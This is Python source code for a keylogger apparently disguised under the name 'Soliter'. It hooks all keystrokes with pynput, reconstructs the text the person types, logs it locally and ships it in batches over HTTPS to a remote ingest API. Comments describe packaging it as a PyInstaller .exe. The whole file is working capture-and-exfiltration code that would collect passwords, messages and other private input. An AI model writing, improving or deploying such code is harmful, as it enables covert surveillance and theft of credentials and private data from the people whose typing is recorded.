import json
import queue
import re
import sys
import threading
import uuid
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from pynput.keyboard import Key, KeyCode, Listener

import constant
from ingest_client import Config, ConfigError, IngestClient, IngestError, load_dotenv_file

# Folder the .exe (or the .py) really sits in. When frozen, __file__ points into
# PyInstaller's temporary unpack folder, which is useless for user-editable files.
if getattr(sys, "frozen", False):
    BASE_DIR = Path(sys.executable).resolve().parent
else:
    BASE_DIR = Path(__file__).resolve().parent

MODIFIERS = {
    Key.shift, Key.shift_l, Key.shift_r,
    Key.ctrl, Key.ctrl_l, Key.ctrl_r,
    Key.alt, Key.alt_l, Key.alt_gr,
    Key.cmd, Key.cmd_l, Key.cmd_r,
}


def format_key(key) -> str:
    """Turn a pressed key into a token: literal char, or a [label]."""
    if isinstance(key, KeyCode) and key.char is not None:
        ch = key.char
        if ch.isprintable():
            return ch
        if ch in ("\n", "\r"):
            return "\n"
        if ch == "\t":
            return "\t"
        code = ord(ch)
        if 1 <= code <= 26:
            return f'[ctrl+{chr(code + 96)}]'
        return ""
    if key in MODIFIERS:
        return ""
    if key == Key.space:
        return " "
    if key == Key.enter:
        return "\n"
    if key == Key.tab:
        return "\t"
    if key == Key.backspace:
        return "\b"
    return f'[{str(key).replace("Key.", "")}]'


def save_keyboard_clicks_in_file(key) -> None:
    """Legacy helper; not used by the listener, kept for compatibility."""
    text = format_key(key)
    if text:
        with open(constant.txt_file_path, "a", encoding="utf-8") as f:
            f.write(text)


class BatchWriter:
    """
    Keeps every bit of I/O off the pynput listener thread.

    feed() is one queue.put_nowait. A single daemon thread does the local log
    write and the HTTPS submit in ~1 s batches, so a slow or dead API can never
    stall typing.
    """

    def __init__(
        self,
        client: IngestClient | None,
        log_path: str,
        *,
        flush_interval: float = 1.0,
        max_batch_keys: int = 200,
        max_queue: int = 50_000,
        session_id: str | None = None,
    ) -> None:
        self._client = client
        self._flush_interval = flush_interval
        self._max_batch_keys = max_batch_keys
        self._max_queue = max_queue
        self._session_id = session_id or uuid.uuid4().hex[:12]

        self._q: queue.Queue[str | None] = queue.Queue()
        self._buf: list[str] = []
        self._line: list[str] = []
        self._recent: list[str] = []
        self._seq = 0
        self.dropped = 0

        self._log = open(log_path, "a", buffering=1, encoding="utf-8")
        self._thread = threading.Thread(target=self._run, name="batch-writer", daemon=True)

    # ---- hook side: no I/O, no print -----------------------------------
    def feed(self, text: str) -> None:
        if not text:
            return
        if self._q.qsize() >= self._max_queue:
            self.dropped += len(text)
            return
        self._q.put_nowait(text)

    # ---- lifecycle -----------------------------------------------------
    def start(self) -> "BatchWriter":
        self._thread.start()
        return self

    def stop(self, timeout: float = 15.0) -> None:
        self._q.put(None)  # sentinel: drain, flush, exit
        self._thread.join(timeout)
        self._log.close()

    # ---- worker --------------------------------------------------------
    def _run(self) -> None:
        while True:
            try:
                item = self._q.get(timeout=self._flush_interval)
            except queue.Empty:
                self._flush()  # timer flush, so partial words still get sent
                continue

            if item is None:
                while True:  # drain leftovers
                    try:
                        rest = self._q.get_nowait()
                    except queue.Empty:
                        break
                    if rest:
                        self._buf.append(rest)
                self._flush()
                return

            self._buf.append(item)
            if len(self._buf) >= self._max_batch_keys:
                self._flush()

    @staticmethod
    def _label(tok: str) -> str:
        return {"\b": "[backspace]", "\n": "[enter]", "\t": "[tab]", " ": "[space]"}.get(tok, tok)

    def _flush(self) -> None:
        if not self._buf:
            return
        tokens = list(self._buf)
        self._buf.clear()

        # rebuild what the person is actually typing
        for tok in tokens:
            if tok == "\b":
                if self._line:
                    self._line.pop()
            elif tok == "\n":
                self._recent.append("".join(self._line))
                del self._recent[:-5]
                self._line.clear()
            elif not (tok.startswith("[") and tok.endswith("]")):
                self._line.append(tok)

        labels = [self._label(t) for t in tokens]
        self._log.write("".join(labels))  # local copy first: never lost

        if self._client is None:
            return

        self._seq += 1
        record: dict[str, Any] = {
            "keys": labels,                     # first, so the preview keeps it
            "line": "".join(self._line)[-200:],
            "recent": self._recent,
            "text": "".join(labels),
            "count": len(tokens),
            "session": self._session_id,
            "seq": self._seq,
            "dropped_so_far": self.dropped,
        }
        try:
            result = self._client.send(
                data=record,
                timestamp=datetime.now(timezone.utc),
                event_id=f"{self._session_id}-{self._seq}",  # stable across retries
            )
            state = "Stored" if result.get("status") == "created" else "duplicate"
            print(f"OK     {state} seq={self._seq} id={result.get('id')}")
        except IngestError as exc:
            label = f"HTTP {exc.status}" if exc.status else "error"
            print(f"ERROR  {label}: {exc} (seq={self._seq} kept locally)", file=sys.stderr)
            with open(constant.DATA_DIR / "soliter-spool.jsonl", "a", encoding="utf-8") as fh:
                fh.write(json.dumps({
                    "event_id": f"{self._session_id}-{self._seq}",
                    "keys": labels,
                    "session": self._session_id,
                    "seq": self._seq,
                }) + "\n")


def run() -> int:
    """Listen for keystrokes and ship them in batches."""
    load_dotenv_file(Path(__file__).with_name(".env"))
    try:
        client = IngestClient(Config.from_env())  # one Session => keep-alive
    except ConfigError as exc:
        print(f"Configuration error: {exc}", file=sys.stderr)
        return 2

    writer = BatchWriter(client, constant.txt_file_path).start()
    writer._log.write(f'\n [ zacatek zaznamu: {datetime.now():%Y-%m-%d %H:%M:%S} ] \n')

    listener = Listener(on_press=lambda k: writer.feed(format_key(k)))
    listener.start()
    print("Soliter is running... Press Ctrl+C to stop.")
    try:
        listener.join()
    except KeyboardInterrupt:
        print("\nFlushing...")
    finally:
        listener.stop()
        writer.stop()
    print(f"Done. Dropped chars: {writer.dropped}")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(run())
    except KeyboardInterrupt:
        sys.exit(130)